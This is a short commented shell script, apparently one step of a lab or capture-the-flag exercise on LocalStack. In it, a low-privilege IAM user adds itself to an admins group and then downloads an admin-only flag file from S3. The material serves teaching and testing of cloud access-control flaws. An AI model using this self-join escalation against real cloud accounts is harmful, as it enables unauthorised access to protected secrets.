# Row 2 (Group self-join, RBAC) · Step 2: Show
echo "== Row 2 · Show =="   # print the step header

as intern-data iam create-user --user-name test1   # control test: before joining, the intern is not an admin (expected: AccessDenied)

as intern-data iam add-user-to-group --group-name oob-admins --user-name intern-data   # the intern adds ITSELF to the admins group (prints nothing on success)
sleep 10   # wait 10 s so LocalStack stops using its cached "not an admin" decision for the intern
as intern-data s3api get-object --bucket oob-it-secrets --key flag2.txt /tmp/x && cat /tmp/x   # download the admin-only file to /tmp/x; && runs cat only if the download worked (prints FLAG 2)

adm iam get-group --group-name oob-admins --query 'Users[].UserName'   # list the members of oob-admins (--query keeps only the user names): intern-data is there
